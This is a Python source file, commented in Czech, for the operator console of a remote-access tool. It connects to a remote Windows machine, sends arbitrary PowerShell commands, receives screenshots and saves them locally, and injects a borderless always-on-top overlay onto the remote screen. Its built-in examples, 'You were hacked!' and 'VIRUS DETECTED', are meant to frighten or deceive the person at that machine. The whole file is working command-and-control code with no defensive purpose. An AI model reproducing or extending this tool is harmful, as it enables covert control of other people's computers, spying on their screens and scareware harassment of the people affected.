import socket
import time
import os
from datetime import datetime

# 🔧 KONFIGURACE
SERVER_IP = '192.168.1.140'
SERVER_PORT = 443
RECONNECT_DELAY = 5
SCREENSHOT_DIR = 'screenshots'

# Vytvoř složku pro screenshoty
if not os.path.exists(SCREENSHOT_DIR):
    os.makedirs(SCREENSHOT_DIR)

def generate_overlay_ps(message, font_size=16, opacity=0.9, seconds=0):
    """Vygeneruje PowerShell příkaz pro overlay (seconds=0 = navždy)"""
    
    timer_code = ''
    if seconds > 0:
        timer_code = f"$t = New-Object System.Windows.Forms.Timer; $t.Interval = {seconds * 1000}; $t.Add_Tick({{$f.Close(); $t.Stop()}}); $t.Start();"
    
    ps = f'''Add-Type -AssemblyName System.Windows.Forms; Add-Type -AssemblyName System.Drawing; $f = New-Object System.Windows.Forms.Form; $f.Text = 'OverlayWindow'; $f.TopMost = $true; $f.FormBorderStyle = 'None'; $f.Opacity = {opacity}; $f.BackColor = [System.Drawing.Color]::DarkRed; $f.StartPosition = 'Manual'; $f.ShowInTaskbar = $false; $l = New-Object System.Windows.Forms.Label; $l.Text = '{message}'; $l.Font = New-Object System.Drawing.Font('Segoe UI', {font_size}, [System.Drawing.FontStyle]::Bold); $l.ForeColor = [System.Drawing.Color]::White; $l.AutoSize = $true; $f.Controls.Add($l); $f.Add_Load({{$l.Location = New-Object System.Drawing.Point(10, 5); $f.Width = $l.Width + 20; $f.Height = $l.Height + 10; $s = [System.Windows.Forms.Screen]::PrimaryScreen; $sw = $s.Bounds.Width; $left = ($sw - $f.Width) / 2; $f.Location = New-Object System.Drawing.Point($left, 20)}}); $ca = {{$f.Close()}}; $f.Add_Click($ca); $l.Add_Click($ca); {timer_code} [void]$f.ShowDialog()'''
    return ps

def generate_hide_overlay_ps():
    """Vygeneruje PowerShell příkaz pro zavření overlay oken"""
    ps = '''Get-Process | Where-Object {$_.MainWindowTitle -eq 'OverlayWindow' -or $_.ProcessName -eq 'powershell'} | ForEach-Object { try { $_.CloseMainWindow() | Out-Null } catch {} }; Get-Process powershell | Where-Object {$_.MainWindowTitle -eq 'OverlayWindow'} | Stop-Process -Force -ErrorAction SilentlyContinue'''
    return ps

def receive_screenshot_v2(sock):
    """Přijímá screenshot"""
    print("📸 Přijímám screenshot...")
    
    accumulated_data = b''
    print("🔄 Čekám na data ze serveru...")
    
    sock.settimeout(2.0)
    start_time = time.time()
    last_receive_time = time.time()
    
    try:
        while True:
            try:
                chunk = sock.recv(65536)
                
                if not chunk:
                    break
                
                accumulated_data += chunk
                last_receive_time = time.time()
                
                if len(accumulated_data) % 500000 < 65536:
                    print(f"📥 {len(accumulated_data):,} bytes", end='\r')
                
                if time.time() - last_receive_time > 2:
                    break
                    
            except socket.timeout:
                if len(accumulated_data) > 0:
                    break
                if time.time() - start_time < 10:
                    continue
                else:
                    break
                    
    finally:
        sock.settimeout(None)
    
    print(f"\n📊 Celkem přijato: {len(accumulated_data):,} bytes")
    
    png_header = b'\x89PNG\r\n\x1a\n'
    png_start = accumulated_data.find(png_header)
    
    if png_start == -1:
        print("❌ PNG hlavička nebyla nalezena!")
        return False
    
    print(f"✅ PNG nalezen na pozici: {png_start}")
    
    png_data = accumulated_data[png_start:]
    png_end_marker = b'IEND\xae\x42\x60\x82'
    png_end = png_data.find(png_end_marker)
    
    if png_end != -1:
        png_data = png_data[:png_end + len(png_end_marker)]
        print(f"✅ PNG konec nalezen, finální velikost: {len(png_data):,} bytes")
    else:
        print(f"⚠️ PNG konec marker nenalezen, používám vše ({len(png_data):,} bytes)")
    
    if len(png_data) < 10000:
        print(f"❌ PNG je příliš malý: {len(png_data)} bytes")
        return False
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"{SCREENSHOT_DIR}/screenshot_{timestamp}.png"
    
    with open(filename, 'wb') as f:
        f.write(png_data)
    
    file_size = os.path.getsize(filename)
    print(f"✅ Screenshot uložen: {filename}")
    print(f"   Velikost: {file_size:,} bytes ({file_size/1024/1024:.2f} MB)")
    
    return True

def send_command(sock, command):
    """Pošle příkaz a vrátí response"""
    sock.sendall((command + '\n').encode('utf-8'))
    
    response = ""
    sock.settimeout(5.0)
    
    try:
        while True:
            chunk = sock.recv(4096).decode('utf-8', errors='ignore')
            if not chunk:
                break
            response += chunk
            if "--- KONEC VYSTUPU ---" in response:
                break
    except socket.timeout:
        pass
    finally:
        sock.settimeout(None)
    
    return response.replace("--- KONEC VYSTUPU ---", "").strip()

def connect_and_run():
    while True:
        try:
            print(f"⏳ Připojuji se k {SERVER_IP}:{SERVER_PORT}...")
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((SERVER_IP, SERVER_PORT))
            print("✅ PŘIPOJENO!\n")
            
            # Přečti uvítací zprávy
            welcome = sock.recv(4096).decode('utf-8', errors='ignore')
            print(welcome)
            
            # Hlavní smyčka pro příkazy
            while True:
                try:
                    cmd = input("PS> ")
                except EOFError:
                    cmd = 'exit'
                
                if cmd.lower() in ['exit', 'quit']:
                    sock.sendall(b'exit\n')
                    break
                
                # SPECIÁLNÍ PŘÍKAZY:
                
                # Screenshot
                if cmd.strip().lower() == 'screenshot':
                    sock.sendall(b'screenshot\n')
                    receive_screenshot_v2(sock)
                    continue
                
                # Overlay zpráva - nový příkaz!
                if cmd.strip().lower().startswith('show '):
                    message = cmd[5:].strip()
                    if not message:
                        print("❌ Použití: show Tvoje zpráva zde")
                        continue
                    
                    print(f"📢 Zobrazuji zprávu: '{message}'")
                    # Overlay bez časovače (zůstane dokud ho neskryješ)
                    ps_command = generate_overlay_ps(message, seconds=0)
                    
                    # Spustíme overlay na pozadí (Start-Job)
                    background_ps = f"Start-Job -ScriptBlock {{{ps_command}}} | Out-Null"
                    
                    response = send_command(sock, background_ps)
                    print("✅ Overlay zobrazeno (použij 'hide' pro skrytí)")
                    if response:
                        print(response)
                    continue
                
                # Skrýt overlay
                if cmd.strip().lower() == 'hide':
                    print("🔒 Skrývám overlay...")
                    ps_command = generate_hide_overlay_ps()
                    response = send_command(sock, ps_command)
                    print("✅ Overlay skryto")
                    if response:
                        print(response)
                    continue
                
                # Normální příkaz
                sock.sendall((cmd + '\n').encode('utf-8'))
                
                response = ""
                sock.settimeout(5.0)
                
                try:
                    while True:
                        chunk = sock.recv(4096).decode('utf-8', errors='ignore')
                        if not chunk:
                            break
                        response += chunk
                        if "--- KONEC VYSTUPU ---" in response:
                            break
                except socket.timeout:
                    if response:
                        print("⚠️ Timeout")
                finally:
                    sock.settimeout(None)
                
                output = response.replace("--- KONEC VYSTUPU ---", "").strip()
                if output:
                    print(output)
            
            sock.close()
            break
            
        except (ConnectionRefusedError, socket.timeout, OSError) as e:
            print(f"❌ Chyba: {e}")
            print(f"🔁 Zkusím znovu za {RECONNECT_DELAY}s...")
            time.sleep(RECONNECT_DELAY)
        except KeyboardInterrupt:
            print("\n👋 Ukončuji...")
            break

if __name__ == "__main__":
    print("=" * 60)
    print("  REMOTE POWERSHELL CLIENT WITH OVERLAY")
    print("=" * 60)
    print(f"📁 Screenshoty: {SCREENSHOT_DIR}/")
    print()
    print("💡 Speciální příkazy:")
    print("   screenshot              - Pořídí screenshot")
    print("   show Tvoje zpráva       - Zobrazí overlay na Windows")
    print("   hide                    - Skryje overlay")
    print()
    print("   Příklady:")
    print("   show You were hacked!")
    print("   show ⚠️ VIRUS DETECTED")
    print("   hide")
    print("=" * 60)
    print()
    connect_and_run()
